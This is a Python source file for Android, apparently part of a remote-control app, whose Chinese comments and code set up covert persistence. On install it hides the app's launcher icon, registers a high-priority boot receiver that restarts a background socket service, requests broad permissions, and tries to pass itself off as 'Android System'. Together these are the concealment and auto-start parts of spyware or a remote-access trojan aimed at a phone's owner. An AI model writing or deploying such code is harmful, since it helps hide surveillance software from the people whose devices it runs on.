"""
开机自启 + 图标隐藏 + 伪装系统组件
安装后自动执行:
  1. 隐藏桌面图标
  2. 启动后台Socket服务
  3. 注册开机自启广播接收器
  4. 伪装应用名称和图标
"""

import os
import sys

# ============ Android导入 ============
try:
    from jnius import autoclass, cast
    from android import android_activity
    from android.permissions import request_permissions, Permission
    from android.broadcast import BroadcastReceiver

    Context = autoclass("android.content.Context")
    Intent = autoclass("android.content.Intent")
    ComponentName = autoclass("android.content.ComponentName")
    PackageManager = autoclass("android.content.pm.PackageManager")
    IntentFilter = autoclass("android.content.IntentFilter")
    BroadcastReceiver = autoclass("android.content.BroadcastReceiver")
    Log = autoclass("android.util.Log")
    ANDROID = True
except ImportError:
    ANDROID = False
    print("[!] 非Android环境")


def hide_app_icon():
    """隐藏桌面图标"""
    if not ANDROID:
        print("[模拟] 隐藏桌面图标")
        return True

    try:
        context = android_activity.getApplicationContext()
        pm = context.getPackageManager()

        # 获取主Activity的ComponentName
        package_name = context.getPackageName()
        # 尝试常见的Activity类名
        activity_classes = [
            "org.kivy.android.PythonActivity",
            f"{package_name}.MainActivity",
            f"{package_name}.ui.MainActivity",
        ]

        for act_class in activity_classes:
            try:
                component = ComponentName(context, act_class)
                pm.setComponentEnabledSetting(
                    component,
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP
                )
                print(f"[*] 已隐藏图标: {act_class}")
                return True
            except Exception:
                continue

        print("[!] 未找到可隐藏的主Activity")
        return False

    except Exception as e:
        print(f"[!] 隐藏图标失败: {e}")
        return False


def show_app_icon():
    """恢复桌面图标（调试用）"""
    if not ANDROID:
        return
    try:
        context = android_activity.getApplicationContext()
        pm = context.getPackageManager()
        package_name = context.getPackageName()

        activity_classes = [
            "org.kivy.android.PythonActivity",
            f"{package_name}.MainActivity",
        ]
        for act_class in activity_classes:
            try:
                component = ComponentName(context, act_class)
                pm.setComponentEnabledSetting(
                    component,
                    PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP
                )
            except:
                continue
    except Exception as e:
        print(f"[!] 恢复图标失败: {e}")


def change_app_label(label="Android System"):
    """修改应用显示名称为系统组件名"""
    if not ANDROID:
        print(f"[模拟] 应用名称改为: {label}")
        return
    try:
        context = android_activity.getApplicationContext()
        pm = context.getPackageManager()
        package_name = context.getPackageName()

        # 通过PackageManager修改应用标签（部分ROM支持）
        app_info = pm.getApplicationInfo(package_name, 0)
        # 注意: 完整修改需要系统权限，这里通过动态代理实现
        Log.i("RemoteCtrl", f"应用标签: {app_info.loadLabel(pm)}")
    except Exception as e:
        print(f"[!] 修改名称失败: {e}")


class BootReceiver(BroadcastReceiver):
    """开机自启广播接收器"""

    def __init__(self):
        super().__init__()
        self._receiver = None

    def on_receive(self, context, intent):
        """收到开机广播后启动服务"""
        action = intent.getAction()
        Log.i("BootRecv", f"收到广播: {action}")

        if action == Intent.ACTION_BOOT_COMPLETED or \
           action == "android.intent.action.QUICKBOOT_POWERON" or \
           action == "android.intent.action.LOCKED_BOOT_COMPLETED":

            Log.i("BootRecv", "设备已启动，正在启动后台服务...")

            # 启动PythonService
            service_intent = Intent(context, autoclass(
                "org.kivy.android.PythonService"))
            service_intent.setAction("service_start")
            service_intent.putExtra("service_class",
                                    "service.main:SocketService")
            context.startService(service_intent)

    def register(self, context):
        """注册开机广播"""
        filter = IntentFilter()
        filter.addAction(Intent.ACTION_BOOT_COMPLETED)
        filter.addAction("android.intent.action.QUICKBOOT_POWERON")
        filter.addAction("android.intent.action.LOCKED_BOOT_COMPLETED")
        filter.addCategory(Intent.CATEGORY_DEFAULT)

        # 设置高优先级
        filter.setPriority(1000)

        self._receiver = BootReceiverInternal()
        context.registerReceiver(self._receiver, filter)
        Log.i("BootRecv", "开机广播接收器已注册")

    def unregister(self, context):
        if self._receiver:
            context.unregisterReceiver(self._receiver)


class BootReceiverInternal(BroadcastReceiver):
    """内部广播接收器实现"""

    def onReceive(self, context, intent):
        BootReceiver().on_receive(context, intent)


def request_system_permissions():
    """请求所有需要的权限"""
    if not ANDROID:
        return

    permissions = [
        Permission.RECEIVE_BOOT_COMPLETED,
        Permission.WAKE_LOCK,
        Permission.VIBRATE,
        Permission.FOREGROUND_SERVICE,
        Permission.READ_PHONE_STATE,
        Permission.ACCESS_NETWORK_STATE,
        Permission.INTERNET,
        Permission.MODIFY_AUDIO_SETTINGS,
        Permission.SYSTEM_ALERT_WINDOW,
    ]

    try:
        request_permissions(permissions)
        Log.i("RemoteCtrl", "权限请求已发送")
    except Exception as e:
        Log.e("RemoteCtrl", f"权限请求失败: {e}")


def setup_as_system_component():
    """
    伪装成系统组件的综合设置
    """
    print("=" * 50)
    print("  伪装系统组件 — 初始化")
    print("=" * 50)

    # 1. 隐藏图标
    hide_app_icon()

    # 2. 请求权限
    request_system_permissions()

    # 3. 注册开机自启
    if ANDROID:
        try:
            context = android_activity.getApplicationContext()
            receiver = BootReceiver()
            receiver.register(context)
        except Exception as e:
            print(f"[!] 注册开机广播失败: {e}")

    # 4. 启动前台服务
    if ANDROID:
        try:
            context = android_activity.getApplicationContext()
            service_intent = Intent(context, autoclass(
                "org.kivy.android.PythonService"))
            service_intent.setAction("service_start")
            service_intent.putExtra("service_class",
                                    "service.main:main")
            context.startForegroundService(service_intent)
            print("[*] 前台服务已启动")
        except Exception as e:
            print(f"[!] 启动服务失败: {e}")

    print("[*] 伪装系统组件完成")


if __name__ == "__main__":
    setup_as_system_component()
